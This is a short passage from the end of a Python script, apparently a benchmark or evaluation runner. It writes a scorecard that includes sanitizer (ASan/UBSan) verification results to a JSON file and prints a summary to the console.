        "c11_asan_ubsan_verification": asan_ubsan,
    }

    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(scorecard, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")

    # Crisp console printout
    print(f"[run_cycle2_arena] Scorecard saved to: {out_path}")
    print(json.dumps(scorecard["summary"], indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
